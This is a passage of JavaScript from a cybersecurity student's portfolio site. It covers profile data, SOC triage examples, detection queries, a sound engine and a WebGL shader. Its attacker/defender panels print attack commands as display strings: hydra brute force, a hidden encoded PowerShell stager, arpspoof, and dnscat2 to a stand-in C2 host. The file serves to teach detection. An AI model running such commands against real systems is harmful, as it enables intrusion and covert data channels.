/**
 * Ebenezer Paul G — Architectural 3D Cybersecurity Portfolio Engine
 * Combines:
 *  - Viki-Studio WebGL Bayer 4x4 Dither + Cell-Noise Flood + Volumetric Portrait Shader
 *  - NiceUnderground Scramble-Decode Identity & Hold-to-Focus Choreography
 *  - Live SOC Triage Feed, Attacker/Defender Lens, Slide-Over Dossiers, 27-Tool Search Matrix, ⌘K & Kali Shell
 */

document.addEventListener('DOMContentLoaded', () => {
  const prefersReducedMotion = window.matchMedia?.('(prefers-reduced-motion: reduce)').matches ?? false;
  const isFinePointer = window.matchMedia?.('(pointer: fine)').matches ?? false;

  // =========================================================================
  // 1. Portfolio Data
  // =========================================================================
  const PROFILE = {
    name: 'Ebenezer Paul G',
    handle: 'ebenezerpaul10',
    headline: 'Cybersecurity Student & Aspiring Security Analyst',
    institution: 'Karunya Institute of Technology and Sciences',
    location: 'Singanallur, Coimbatore',
    timezone: 'IST (Asia/Kolkata · UTC+5:30)',
    osPrimary: 'Kali Linux (Hyprland Wayland)',
    osSecondary: 'Windows (Dual-Boot)',
    email: 'ebenezerpaul787@gmail.com',
    phone: '+91 79045 09223',
    github: 'https://github.com/ebenezerpaul10',
    linkedin: 'https://www.linkedin.com/in/ebenezer-paul-dev',
    availability: 'Available for Internships & Security Analyst Roles',
  };

  const SOC_EVENTS = [
    {
      sev: 'HIGH',
      cls: 'high',
      msg: 'Sysmon ID 1: powershell.exe -EncodedCommand JABz...',
      time: '00:14s',
      verdict:
        'TRUE POSITIVE ESCALATION [MITRE T1059.001]: Decode Base64 payload, correlate parent process (winword/cmd), inspect Sysmon Event ID 3 outbound socket, and isolate endpoint if C2 confirmed.',
    },
    {
      sev: 'MED',
      cls: 'med',
      msg: 'auth.log: 48 failed sshd attempts from 185.220.101.x -> Accepted publickey?',
      time: '00:29s',
      verdict:
        'TRIAGE PIVOT [MITRE T1110]: Automated scanner noise if zero Event 4624/Accepted follows. Escalate immediately if single success appears from same ASN within +/-15m.',
    },
    {
      sev: 'MED',
      cls: 'med',
      msg: 'Suricata ET SCAN: Sequential SYN sweep across top 100 ports (-sS -T4)',
      time: '00:41s',
      verdict:
        'RECON DETECTED [MITRE T1046]: Correlate source IP against authorized vulnerability scan schedule; block at UFW/perimeter if external.',
    },
    {
      sev: 'HIGH',
      cls: 'high',
      msg: 'tshark DNS: 60s +/-2s periodic TXT queries to high-entropy hex subdomain',
      time: '00:58s',
      verdict:
        'C2 BEACONING SUSPECT [MITRE T1071.004]: Regular inter-arrival jitter + base32/hex subdomain entropy indicates DNS tunneling. Extract full PCAP conversation and check host process.',
    },
    {
      sev: 'LOW',
      cls: 'low',
      msg: 'Wazuh FIM: /etc/ssh/sshd_config checksum verified (PermitRootLogin no)',
      time: '01:12s',
      verdict:
        'BASELINE HEALTHY: CIS Linux hardening control intact. No unauthorized privilege escalation or persistence modification.',
    },
  ];

  const DOMAINS_DETAIL = [
    {
      code: 'DOMAIN 01 // BLUE TEAM OPS',
      title: 'SOC & Threat Monitoring',
      summary:
        'Ingesting Linux auth logs and Windows Sysmon telemetry into Wazuh and Splunk to separate noisy scanner traffic from genuine credential compromise and persistence.',
      defenderLabel: 'WHAT THE ANALYST DETECTS (SIEM / SYSMON)',
      defenderTrace:
        'index=security (EventCode=4625 OR EventCode=4624)\n| stats count(eval(EventCode=4625)) as fails, count(eval(EventCode=4624)) as ok by src_ip\n| where fails > 20 AND ok > 0\n// Pivot -> Sysmon Event ID 1 (ProcessCreate) + ID 3 (NetworkConnect)',
      attackerLabel: 'WHAT THE ATTACKER EXECUTES',
      attackerTrace:
        '$ hydra -L users.txt -P rockyou.txt ssh://10.10.10.42 -t 4\n$ powershell.exe -NoP -NonI -W Hidden -Enc <base64_stager>',
      signals: [
        'Windows Event IDs 4624 / 4625 / 4688 & Sysmon 1 / 3 correlation',
        'MITRE ATT&CK technique tagging & L1 containment runbooks',
        'SSH auth.log burst vs. successful ASN login pivots',
      ],
      tools: ['Wazuh', 'Splunk', 'Sysmon', 'Suricata', 'Linux Logs'],
    },
    {
      code: 'DOMAIN 02 // PACKET WIRE',
      title: 'Network & Wi-Fi Security',
      summary:
        'Inspecting raw PCAPs and live wire traffic to expose DNS tunneling entropy, periodic C2 callbacks, ARP spoofing bursts, and strict firewall posture.',
      defenderLabel: 'WHAT THE ANALYST DETECTS (TSHARK / SURICATA)',
      defenderTrace:
        '$ tshark -r capture.pcap -Y "dns.flags.response == 0" -T fields -e frame.time_relative -e ip.src -e dns.qry.name\n$ tshark -r capture.pcap -q -z conv,ip | head -n 20\n// Flag: periodic 60s +/- jitter + high-entropy subdomain labels',
      attackerLabel: 'WHAT THE ATTACKER EXECUTES',
      attackerTrace:
        '$ arpspoof -i wlan0 -t 192.168.1.10 192.168.1.1\n$ dnscat2 --dns server=c2.attacker.tld --secret=key',
      signals: [
        'Protocol hierarchy & endpoint conversation baselining',
        'DNS inter-arrival beacon interval & TXT ratio analysis',
        'UFW / iptables strict egress and service isolation',
      ],
      tools: ['Wireshark', 'tshark', 'Tcpdump', 'Suricata', 'Snort'],
    },
    {
      code: 'DOMAIN 03 // EXPOSURE AUDIT',
      title: 'VAPT & Enumeration',
      summary:
        'Controlled host discovery, service fingerprinting, and vulnerability validation in isolated lab targets — mapping every probe directly to IDS log signatures.',
      defenderLabel: 'WHAT THE ANALYST DETECTS (IDS / FIREWALL LOGS)',
      defenderTrace:
        '$ tail -f /var/log/suricata/fast.log | grep -i "SCAN"\n[Alert] ET SCAN Nmap Scripting Engine User-Agent Detected\n[Alert] ET SCAN Potential SSH Scan OUTBOUND',
      attackerLabel: 'WHAT THE ATTACKER EXECUTES',
      attackerTrace:
        '$ nmap -sS -sV -sC -Pn --top-ports 100 10.10.10.0/24\n$ masscan -p1-65535 10.10.10.0/24 --rate=1000',
      signals: [
        'TCP half-open SYN state & NSE script fingerprint recognition',
        'Banner grabbing & misconfigured service exposure remediation',
        'Bridging pentest enumeration directly to Sigma/Snort rules',
      ],
      tools: ['Nmap', 'Masscan', 'Netcat', 'Metasploit', 'Hydra'],
    },
    {
      code: 'DOMAIN 04 // INCIDENT RESPONSE',
      title: 'DFIR & Memory Forensics',
      summary:
        'Reconstructing incident timelines from volatile RAM dumps, disk artifacts, and packet streams to uncover injected processes and lateral movement.',
      defenderLabel: 'WHAT THE ANALYST DETECTS (VOLATILITY / AUTOPSY)',
      defenderTrace:
        '$ vol -f memdump.raw windows.pstree\n$ vol -f memdump.raw windows.malfind\n$ vol -f memdump.raw windows.netscan\n// Isolate hollow processes, RWX regions & unbacked sockets',
      attackerLabel: 'WHAT THE ATTACKER EXECUTES',
      attackerTrace:
        '// Reflective DLL injection into svchost.exe\n// Clearing Security.evtx -> leaves Event ID 1102 audit trail',
      signals: [
        'Volatile process tree, DLL & handle anomaly hunting',
        'Disk timeline artifact recovery & persistence carving',
        'Structured IOC extraction scripts in Python',
      ],
      tools: ['Volatility', 'Autopsy', 'tshark', 'Python'],
    },
    {
      code: 'DOMAIN 05 // WEB APPSEC',
      title: 'Application Security',
      summary:
        'Intercepting HTTP(S) traffic, replaying session/JWT flows, fuzzing endpoints, and validating OWASP Top-10 flaws with secure code fixes.',
      defenderLabel: 'WHAT THE ANALYST DETECTS (WAF / APP LOGS)',
      defenderTrace:
        '// Burp / WAF anomaly signatures:\n401/403 spike -> sequential /api/v1/users/{id} IDOR probe\nSQLi payload attempt -> enforce parameterized prepared statements',
      attackerLabel: 'WHAT THE ATTACKER EXECUTES',
      attackerTrace:
        '$ ffuf -u https://target.lab/FUZZ -w common.txt -mc 200,403\n$ sqlmap -u "https://target.lab/item?id=4" --batch --dbs',
      signals: [
        'IDOR, broken auth & JWT/session tampering verification',
        'Targeted endpoint & parameter fuzzing workflows',
        'Input validation & parameterized-query remediation',
      ],
      tools: ['Burp Suite', 'FFUF', 'Gobuster', 'SQLMap', 'JavaScript'],
    },
  ];

  const LAB_PROJECTS = [
    {
      id: 'soc-siem-triage',
      num: '01',
      title: 'SOC SIEM Alert Triage & Detection Lab',
      category: 'SOC / Blue Team',
      year: '2026',
      pipeline: 'Linux Auth + Sysmon  →  Wazuh / Splunk  →  Correlation Rules  →  L1 Incident Notes',
      summary:
        'Simulated enterprise detection pipeline ingesting Linux auth logs and Windows Sysmon events into Wazuh/Splunk to surface brute-force bursts, encoded PowerShell, and persistence attempts.',
      highlights: [
        'Authored custom correlation rules to separate benign admin noise from credential-stuffing spikes.',
        'Built repeatable L1 triage checklists mapping raw event IDs (4625, 4688, Sysmon 1/3) to MITRE ATT&CK techniques.',
        'Practiced end-to-end incident notes: scope, timeline, IOCs, and containment steps.',
      ],
      stack: ['Wazuh', 'Splunk', 'Sysmon', 'Suricata', 'Linux Logs'],
    },
    {
      id: 'pcap-threat-hunt',
      num: '02',
      title: 'PCAP Threat Hunting & Traffic Forensics',
      category: 'Network & DFIR',
      year: '2026',
      pipeline: 'Raw PCAP Capture  →  tshark / Wireshark  →  Entropy & Jitter  →  IOC Timeline',
      summary:
        'Deep packet capture investigation workflow isolating anomalous DNS query entropy, periodic C2 beaconing intervals, and unencrypted credential leaks across multi-host captures.',
      highlights: [
        'Used Wireshark display filters and tshark CLI pipelines to extract suspicious HTTP payloads and SMB transfers.',
        'Reconstructed attacker lateral movement timelines from SYN/ACK handshake anomalies and ARP spoofing bursts.',
        'Automated quick IOC summary extraction with Python & Tcpdump.',
      ],
      stack: ['Wireshark', 'tshark', 'Tcpdump', 'Python', 'Netcat'],
    },
    {
      id: 'owasp-appsec-recon',
      num: '03',
      title: 'OWASP Top-10 Web Recon & Interception Lab',
      category: 'AppSec / Offensive',
      year: '2026',
      pipeline: 'Gobuster / FFUF  →  Burp Repeater  →  Auth / IDOR / SQLi  →  Patch Verification',
      summary:
        'Hands-on web security assessment environment focused on request tampering, broken access control (IDOR), SQL injection verification, and directory enumeration.',
      highlights: [
        'Intercepted and replayed JWT/session requests in Burp Suite Repeater & Intruder.',
        'Combined Gobuster and FFUF wordlists for endpoint discovery before manual parameter fuzzing.',
        'Documented proof-of-concept steps paired with input-validation and parameterized-query fixes.',
      ],
      stack: ['Burp Suite', 'FFUF', 'Gobuster', 'SQLMap', 'JavaScript'],
    },
    {
      id: 'kali-hyprland-workstation',
      num: '04',
      title: 'Hardened Kali Hyprland + Dual-Boot Setup',
      category: 'System Hardening',
      year: '2026',
      pipeline: 'Kali Wayland (Hyprland)  +  Windows 11 Dual-Boot  →  UFW / SSH Hygiene  →  Dotfiles',
      summary:
        'Daily-driver dual-boot security workstation running Kali Linux under the Hyprland Wayland compositor alongside Windows, tuned for fast keyboard-driven analysis and clean OS isolation.',
      highlights: [
        'Configured tiled terminal workspaces for simultaneous packet capture, recon, and documentation.',
        'Maintained strict firewall defaults, clean SSH key hygiene, and separated offensive/testing VMs.',
        'Automated environment bootstrap and dotfiles with Bash & Git.',
      ],
      stack: ['Kali Linux', 'Hyprland', 'Windows Dual-Boot', 'Bash', 'Git'],
    },
  ];

  const SKILL_GROUPS = [
    {
      category: 'Network & Recon',
      items: [
        { name: 'Nmap', role: 'Host discovery, service & NSE script scanning' },
        { name: 'Wireshark', role: 'GUI deep packet inspection & stream carving' },
        { name: 'tshark', role: 'Scriptable CLI PCAP filtering & field extraction' },
        { name: 'Tcpdump', role: 'Lightweight raw traffic capture on Linux' },
        { name: 'Netcat', role: 'TCP/UDP probing, banner grabbing & listeners' },
        { name: 'Masscan', role: 'High-speed asynchronous port sweeps' },
      ],
    },
    {
      category: 'SOC, Blue Team & DFIR',
      items: [
        { name: 'Splunk', role: 'SPL log search, dashboards & alert correlation' },
        { name: 'Wazuh', role: 'Host-based telemetry, FIM & SIEM alerting' },
        { name: 'Suricata', role: 'Network IDS/IPS signature & EVE JSON logging' },
        { name: 'Snort', role: 'Packet-level intrusion rules & traffic matching' },
        { name: 'Sysmon', role: 'Granular Windows process & network telemetry' },
        { name: 'Autopsy', role: 'Disk image artifact recovery & timeline analysis' },
        { name: 'Volatility', role: 'RAM forensics, injected process & handle hunting' },
      ],
    },
    {
      category: 'Offensive & Web AppSec',
      items: [
        { name: 'Burp Suite', role: 'HTTP(S) proxy, Repeater & auth flow auditing' },
        { name: 'Metasploit', role: 'Controlled vulnerability validation in lab targets' },
        { name: 'Gobuster', role: 'Directory, vhost & DNS brute-force enumeration' },
        { name: 'FFUF', role: 'Fast web parameter & endpoint fuzzing' },
        { name: 'SQLMap', role: 'Automated SQL injection detection & verification' },
        { name: 'Hydra', role: 'Authentication resilience & lockout testing' },
        { name: 'John the Ripper', role: 'Password hash auditing & policy strength checks' },
      ],
    },
    {
      category: 'Systems & Scripting',
      items: [
        { name: 'Kali Linux (Hyprland)', role: 'Primary Wayland tiling security environment' },
        { name: 'Windows', role: 'Dual-boot target testing & Sysmon/Event Log analysis' },
        { name: 'Python', role: 'Security automation, socket tools & log parsers' },
        { name: 'Bash', role: 'CLI pipelines, recon chaining & system hardening' },
        { name: 'C / C++', role: 'Low-level systems & memory concepts' },
        { name: 'JavaScript', role: 'Web mechanics, DOM security & frontend tooling' },
        { name: 'Git', role: 'Version-controlled workflows & lab documentation' },
      ],
    },
  ];

  const CORE_DUMP_ENTRIES = [
    {
      id: 'dns-beaconing-pcap',
      code: '0x01 // PCAP FORENSICS',
      title: 'Anatomizing a Suspicious PCAP: DNS Beaconing vs Normal Traffic',
      readTime: '3 MIN READ',
      excerpt: 'How to spot periodic C2 callbacks and high-entropy subdomain tunneling inside noisy enterprise captures.',
      content: [
        'When triaging an unfamiliar packet capture, jumping straight into raw TCP payloads causes tunnel vision. Start from protocol hierarchy and endpoint conversations to establish baseline traffic.',
        'Normal DNS traffic is bursty and tied to browser or OS service activity. Suspicious DNS tunneling or C2 beaconing reveals itself through consistent inter-arrival intervals (e.g., every 60s +/- jitter), unusually long hex/base32 subdomain labels, and high NXDOMAIN or TXT record ratios.',
        'By piping tshark into quick frequency distributions, an analyst can isolate the top anomalous queried base domains in under 30 seconds before pivoting into host process telemetry.',
      ],
      commands: [
        'tshark -r capture.pcap -Y "dns.flags.response == 0" -T fields -e frame.time_relative -e ip.src -e dns.qry.name',
        'tshark -r capture.pcap -q -z conv,ip | head -n 20',
      ],
    },
    {
      id: 'soc-triage-playbook',
      code: '0x02 // SOC PLAYBOOK',
      title: 'L1 Alert Triage: Separating Brute-Force Noise from Compromise',
      readTime: '4 MIN READ',
      excerpt: 'A practical 4-step decision tree for turning noisy failed-login alerts into confident true-positive escalations.',
      content: [
        'Every internet-facing SSH or RDP port attracts automated scanners. A spike in Event ID 4625 or /var/log/auth.log failures alone is rarely a crisis — the pivot happens when failures immediately precede a single successful login (Event ID 4624 / Accepted password) from the same ASN or subnet.',
        'Step 1: Verify source IP reputation and whether the target account is valid or disabled. Step 2: Check a +/-15 minute window for a successful auth or MFA prompt.',
        'Step 3: Inspect child processes via Sysmon Event ID 1 (whoami, net user, encoded PowerShell) and outbound network connections (Sysmon Event ID 3). Step 4: Document timeline, isolate host if confirmed, and tune threshold rules.',
      ],
      commands: [
        'index=security EventCode=4625 | stats count by src_ip, TargetUserName | where count > 20',
        'grep -E "Failed|Accepted" /var/log/auth.log | tail -n 40',
      ],
    },
    {
      id: 'kali-hyprland-dualboot',
      code: '0x03 // WORKSTATION',
      title: 'Why I Run Kali Linux on Hyprland (With Windows Dual-Boot)',
      readTime: '3 MIN READ',
      excerpt: 'Organizing a keyboard-first Wayland tiling environment for packet analysis, recon, and dual-OS lab testing.',
      content: [
        'During live lab investigations, overlapping floating windows slow you down. Hyprland’s dynamic tiling lets me keep Wireshark or Burp Suite on workspace 1, multi-pane tmux/Nmap terminals on workspace 2, and markdown incident notes on workspace 3 with instant keybind switching.',
        'Maintaining Windows on a separate dual-boot partition gives me hands-on familiarity with both sides of the enterprise landscape: Linux CLI tooling and native Windows Event Viewer, Sysmon telemetry, PowerShell behavior, and Registry artifacts.',
      ],
      commands: [
        'hyprctl workspaces -j | jq ".[].name"',
        'sudo ss -tunapl | grep LISTEN',
      ],
    },
    {
      id: 'nmap-firewall-logs',
      code: '0x04 // RECON & DETECTION',
      title: 'Nmap Scan Signatures: What Defenders Actually See in Logs',
      readTime: '3 MIN READ',
      excerpt: 'Connecting offensive enumeration flags (-sS, -sV, -T4) directly to Suricata/Snort alert triggers.',
      content: [
        'Learning offensive tools makes you a sharper Blue Team analyst. Running default Nmap -sV or -T4 scans against a Suricata-monitored segment immediately illuminates how fast sequential SYN packets across high ports trip ET SCAN signatures.',
        'Understanding TCP half-open states, user-agent strings during NSE HTTP scripts, and timing templates bridges the gap between pentesting and SOC detection engineering.',
      ],
      commands: [
        'nmap -sS -sV -Pn --top-ports 100 10.10.10.0/24',
        'tail -f /var/log/suricata/fast.log | grep -i "SCAN"',
      ],
    },
  ];

  // =========================================================================
  // 2. Web Audio Synthesizer
  // =========================================================================
  class SoundEngine {
    constructor() {
      this.ctx = null;
      this.master = null;
      this.jazzGain = null;
      this.sfxEnabled = !prefersReducedMotion;
      this.jazzEnabled = false;
      this.jazzTimer = null;
      this.chordIdx = 0;
      this.unlocked = false;
    }

    unlock() {
      this.unlocked = true;
      if (this.ctx?.state === 'suspended') this.ctx.resume().catch(() => {});
    }

    ensure() {
      if (!this.unlocked) return null;
      if (!this.ctx) {
        const AC = window.AudioContext || window.webkitAudioContext;
        if (!AC) return null;
        this.ctx = new AC();
        this.master = this.ctx.createGain();
        this.master.gain.value = 0.72;
        this.master.connect(this.ctx.destination);
        this.jazzGain = this.ctx.createGain();
        this.jazzGain.gain.value = 0.08;
        this.jazzGain.connect(this.master);
      }
      if (this.ctx.state === 'suspended') this.ctx.resume().catch(() => {});
      return this.ctx;
    }

    playHover() {
      if (!this.sfxEnabled) return;
      const ctx = this.ensure();
      if (!ctx || !this.master) return;
      const t = ctx.currentTime;
      const osc = ctx.createOscillator();
      const g = ctx.createGain();
      osc.type = 'sine';
      osc.frequency.setValueAtTime(640, t);
      osc.frequency.exponentialRampToValueAtTime(860, t + 0.04);
      g.gain.setValueAtTime(0.001, t);
      g.gain.linearRampToValueAtTime(0.02, t + 0.008);
      g.gain.exponentialRampToValueAtTime(0.0005, t + 0.05);
      osc.connect(g);
      g.connect(this.master);
      osc.start(t);
      osc.stop(t + 0.055);
    }

    playClick() {
      if (!this.sfxEnabled) return;
      const ctx = this.ensure();
      if (!ctx || !this.master) return;
      const t = ctx.currentTime;
      const osc = ctx.createOscillator();
      const g = ctx.createGain();
      osc.type = 'triangle';
      osc.frequency.setValueAtTime(480, t);
      osc.frequency.exponentialRampToValueAtTime(300, t + 0.05);
      g.gain.setValueAtTime(0.001, t);
      g.gain.linearRampToValueAtTime(0.045, t + 0.006);
      g.gain.exponentialRampToValueAtTime(0.0005, t + 0.065);
      osc.connect(g);
      g.connect(this.master);
      osc.start(t);
      osc.stop(t + 0.07);
    }

    playKeystroke() {
      if (!this.sfxEnabled) return;
      const ctx = this.ensure();
      if (!ctx || !this.master) return;
      const t = ctx.currentTime;
      const osc = ctx.createOscillator();
      const g = ctx.createGain();
      osc.type = 'sine';
      osc.frequency.setValueAtTime(260 + Math.random() * 120, t);
      osc.frequency.exponentialRampToValueAtTime(130, t + 0.022);
      g.gain.setValueAtTime(0.018, t);
      g.gain.exponentialRampToValueAtTime(0.0005, t + 0.028);
      osc.connect(g);
      g.connect(this.master);
      osc.start(t);
      osc.stop(t + 0.032);
    }

    startJazz() {
      this.unlock();
      const ctx = this.ensure();
      if (!ctx || !this.jazzGain || this.jazzEnabled) return;
      this.jazzEnabled = true;
      const prog = [
        [174.61, 220.0, 261.63, 329.63],
        [164.81, 196.0, 246.94, 293.66],
        [146.83, 174.61, 220.0, 261.63],
        [130.81, 164.81, 196.0, 246.94],
      ];
      const bar = () => {
        if (!this.jazzEnabled || !this.ctx || !this.jazzGain) return;
        const t = this.ctx.currentTime;
        const notes = prog[this.chordIdx++ % prog.length];
        notes.forEach((f, idx) => {
          const osc = this.ctx.createOscillator();
          const flt = this.ctx.createBiquadFilter();
          const g = this.ctx.createGain();
          osc.type = 'sine';
          osc.frequency.setValueAtTime(f, t + idx * 0.07);
          flt.type = 'lowpass';
          flt.frequency.setValueAtTime(580, t);
          g.gain.setValueAtTime(0.0001, t + idx * 0.07);
          g.gain.linearRampToValueAtTime(0.06, t + idx * 0.07 + 0.09);
          g.gain.exponentialRampToValueAtTime(0.0005, t + 2.9);
          osc.connect(flt);
          flt.connect(g);
          g.connect(this.jazzGain);
          osc.start(t + idx * 0.07);
          osc.stop(t + 3.0);
        });
      };
      bar();
      this.jazzTimer = window.setInterval(bar, 3100);
    }

    stopJazz() {
      this.jazzEnabled = false;
      if (this.jazzTimer !== null) {
        clearInterval(this.jazzTimer);
        this.jazzTimer = null;
      }
    }
  }

  const soundEngine = new SoundEngine();
  const unlockOnce = () => {
    soundEngine.unlock();
    window.removeEventListener('pointerdown', unlockOnce);
    window.removeEventListener('keydown', unlockOnce);
  };
  window.addEventListener('pointerdown', unlockOnce, { passive: true });
  window.addEventListener('keydown', unlockOnce, { passive: true });

  // =========================================================================
  // 3. NiceUnderground Text Scramble & Preloader Choreography
  // =========================================================================
  const SCRAMBLE_GLYPHS = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789/_#*+';

  function scrambleReveal(el, targetText, durationMs = 900) {
    if (!el) return;
    if (prefersReducedMotion) {
      el.textContent = targetText;
      return;
    }
    const start = performance.now();
    const len = targetText.length;
    function frame(now) {
      const progress = Math.min(1, (now - start) / durationMs);
      const revealedCount = Math.floor(progress * len);
      let out = '';
      for (let i = 0; i < len; i++) {
        const ch = targetText[i];
        if (ch === ' ' || ch === '/' || ch === '.') {
          out += ch;
        } else if (i < revealedCount) {
          out += ch;
        } else {
          out += SCRAMBLE_GLYPHS[Math.floor(Math.random() * SCRAMBLE_GLYPHS.length)];
        }
      }
      el.textContent = out;
      if (progress < 1) {
        requestAnimationFrame(frame);
      } else {
        el.textContent = targetText;
      }
    }
    requestAnimationFrame(frame);
  }

  // Bind scramble-on-hover elements
  document.querySelectorAll('[data-scramble="true"]').forEach((el) => {
    const targetSpan = el.querySelector('span:last-child') || el;
    const orig = targetSpan.textContent.trim();
    el.addEventListener('pointerenter', () => {
      soundEngine.playHover();
      scrambleReveal(targetSpan, orig, 340);
    });
  });

  document.querySelectorAll('.arch-btn').forEach((btn) => {
    const wrap = btn.querySelector('.scramble-wrap');
    if (!wrap) return;
    const orig = wrap.getAttribute('data-scramble-text') || wrap.textContent.trim();
    btn.addEventListener('pointerenter', () => {
      soundEngine.playHover();
      scrambleReveal(wrap, orig, 380);
    });
  });

  // Preloader 00% -> 100% then reveal Hero Name & Staggered Lines
  const preloader = document.getElementById('preloader');
  const preloaderPercent = document.getElementById('preloaderPercent');

  function finishPreloader() {
    if (preloader) preloader.classList.add('is-done');
    document.body.classList.remove('is-preloading');
    document.body.classList.add('is-ready');

    document.querySelectorAll('[data-decode]').forEach((el, idx) => {
      const target = el.getAttribute('data-decode') || el.textContent;
      window.setTimeout(() => scrambleReveal(el, target, 680), idx * 90);
    });
  }

  if (prefersReducedMotion) {
    finishPreloader();
  } else {
    const preStart = performance.now();
    const tickPre = (now) => {
      const pct = Math.min(100, Math.floor(((now - preStart) / 380) * 100));
      if (preloaderPercent) preloaderPercent.textContent = `${String(pct).padStart(2, '0')}%`;
      if (pct < 100) {
        requestAnimationFrame(tickPre);
      } else {
        finishPreloader();
      }
    };
    requestAnimationFrame(tickPre);
    window.setTimeout(() => {
      if (document.body.classList.contains('is-preloading')) finishPreloader();
    }, 650);
  }

  // Click name to re-run scramble decode
  document.getElementById('mainId')?.addEventListener('click', () => {
    soundEngine.playClick();
    document.querySelectorAll('#mainId [data-decode]').forEach((el, idx) => {
      const target = el.getAttribute('data-decode') || el.textContent;
      window.setTimeout(() => scrambleReveal(el, target, 850), idx * 110);
    });
  });

  // =========================================================================
  // 4. Viki-Studio WebGL Portrait Shader (Bayer 4x4 + Flood + Volumetric 3D)
  // =========================================================================
  const portraitCanvas = document.getElementById('portraitCanvas');
  const portraitWrap = document.getElementById('portraitCanvasWrap');
  const portraitImg = document.getElementById('portraitSourceImg');
  const portraitCoords = document.getElementById('portraitCoords');
  let portraitMode = 'volumetric';

  function initPortraitWebGL() {
    if (!portraitCanvas || !portraitWrap || !portraitImg) return;
    const gl = portraitCanvas.getContext('webgl', { alpha: true, antialias: true });
    if (!gl) {
      portraitWrap.classList.add('is-fallback');
      return;
    }

    const vsSrc = `
      attribute vec2 aPos;
      varying vec2 vUv;
      void main() {
        vUv = aPos * 0.5 + 0.5;
        vUv.y = 1.0 - vUv.y;
        gl_Position = vec4(aPos, 0.0, 1.0);
      }
    `;

    const fsSrc = `
      precision highp float;
      uniform sampler2D uTex;
      uniform float uTime;
      uniform float uReveal;
      uniform float uMode; // 0: volumetric, 1: dither, 2: points, 3: flat
      uniform float uLightTheme;
      uniform vec2 uMouse;
      uniform float uHover;
      uniform vec2 uRes;
      varying vec2 vUv;

      float hash21(vec2 p) {
        return fract(sin(dot(p, vec2(127.1, 311.7))) * 43758.5453);
      }

      // Viki-Studio 4x4 Bayer Ordered Dither Matrix
      bool bayer4x4(float brightness, vec2 pos, float cell) {
        if (brightness > 16.0 / 17.0) return false;
        if (brightness < 1.0 / 17.0) return true;
        vec2 pixel = floor(mod(pos / max(cell, 1.0), 4.0));
        int x = int(pixel.x);
        int y = int(pixel.y);
        if (x == 0) {
          if (y == 0) return brightness < 16.0 / 17.0;
          if (y == 1) return brightness < 5.0 / 17.0;
          if (y == 2) return brightness < 13.0 / 17.0;
          return brightness < 1.0 / 17.0;
        } else if (x == 1) {
          if (y == 0) return brightness < 8.0 / 17.0;
          if (y == 1) return brightness < 12.0 / 17.0;
          if (y == 2) return brightness < 4.0 / 17.0;
          return brightness < 9.0 / 17.0;
        } else if (x == 2) {
          if (y == 0) return brightness < 14.0 / 17.0;
          if (y == 1) return brightness < 2.0 / 17.0;
          if (y == 2) return brightness < 15.0 / 17.0;
          return brightness < 3.0 / 17.0;
        } else {
          if (y == 0) return brightness < 6.0 / 17.0;
          if (y == 1) return brightness < 10.0 / 17.0;
          if (y == 2) return brightness < 7.0 / 17.0;
          return brightness < 11.0 / 17.0;
        }
      }

      void main() {
        vec2 mouseUv = vec2(uMouse.x * 0.5 + 0.5, 1.0 - (uMouse.y * 0.5 + 0.5));
        float distM = distance(vUv, mouseUv);
        float ripple = sin(distM * 26.0 - uTime * 4.5) * exp(-distM * 4.5) * uHover * 0.012;

        // Volumetric chromatic refraction offset (active on hover ripple)
        float chroma = (uMode < 0.5) ? (uHover * 0.0085) : (uHover * 0.002);
        vec2 dir = normalize(vUv - mouseUv + 0.0001);
        vec2 uvBase = vUv + dir * ripple;

        vec4 texC = texture2D(uTex, uvBase);
        float rC = texture2D(uTex, uvBase + dir * chroma).r;
        float bC = texture2D(uTex, uvBase - dir * chroma).b;
        vec3 col = vec3(rC, texC.g, bC);

        // Studio white background removal -> protect smile/teeth only & key outer studio white cleanly
        float minCh = min(min(texC.r, texC.g), texC.b);
        float maxCh = max(max(texC.r, texC.g), texC.b);
        float sat = maxCh - minCh;
        float teethDist = length((vUv - vec2(0.50, 0.565)) * vec2(2.2, 3.2));
        float teethProtect = 1.0 - smoothstep(0.08, 0.16, teethDist);
        float eyeDist = length((vUv - vec2(0.50, 0.42)) * vec2(1.6, 4.2));
        float eyeProtect = 1.0 - smoothstep(0.14, 0.24, eyeDist);
        float protectMask = max(teethProtect, eyeProtect);
        float bgMask = (1.0 - protectMask) * smoothstep(0.74, 0.90, minCh) * (1.0 - smoothstep(0.04, 0.14, sat));
        float radialVig = smoothstep(0.98, 0.56, length(vUv - vec2(0.5, 0.48)));
        float subjectAlpha = clamp((1.0 - bgMask) * (0.4 + 0.6 * radialVig), 0.0, 1.0);

        // Cell-Noise Flood Reveal (guaranteed 100% completion at uReveal = 1.0)
        vec2 cell = floor(gl_FragCoord.xy / 12.0);
        float n = hash21(cell);
        float floodD = length(vUv - 0.5) * 1.15;
        float floodGate = step(floodD * 0.44 + n * 0.42, uReveal * 0.96);

        float luma = dot(col, vec3(0.299, 0.587, 0.114));
        vec3 bgCol = (uLightTheme > 0.5) ? vec3(0.953, 0.953, 0.953) : vec3(0.030, 0.028, 0.026);
        vec3 goldTint = vec3(0.83, 0.66, 0.33);
        vec3 boneCol = (uLightTheme > 0.5) ? vec3(0.13, 0.13, 0.12) : vec3(0.92, 0.90, 0.86);

        vec3 outCol = mix(bgCol, col, subjectAlpha);

        if (uMode > 0.5 && uMode < 1.5) {
          // Mode 1: Viki-Studio 4x4 Bayer Ordered Dither
          bool ink = bayer4x4(luma * 1.08, gl_FragCoord.xy, 2.0);
          vec3 dithered = ink ? mix(bgCol, goldTint, 0.10) : mix(boneCol, goldTint, 0.34);
          float lens = smoothstep(0.28, 0.08, distM) * uHover;
          outCol = mix(dithered, col, lens * 0.85) * subjectAlpha + bgCol * (1.0 - subjectAlpha);
        } else if (uMode > 1.5 && uMode < 2.5) {
          // Mode 2: Point Matrix / Halftone Grid
          vec2 gridUv = fract(vUv * 54.0) - 0.5;
          float dotR = length(gridUv);
          float radius = mix(0.08, 0.46, luma) * subjectAlpha;
          float pt = smoothstep(radius + 0.05, radius - 0.05, dotR);
          vec3 ptCol = mix(col, goldTint, 0.38);
          outCol = mix(bgCol, ptCol, pt);
        } else if (uMode < 0.5) {
          // Mode 0: Volumetric 3D Glass & Subtle Gold Rim
          float edgeFresnel = pow(1.0 - radialVig, 2.0) * subjectAlpha;
          outCol += goldTint * edgeFresnel * 0.22;
          bool shadowBit = bayer4x4(luma + 0.28, gl_FragCoord.xy, 2.0);
          if (shadowBit && subjectAlpha > 0.2) {
            outCol = mix(outCol, outCol * 0.88, 0.18);
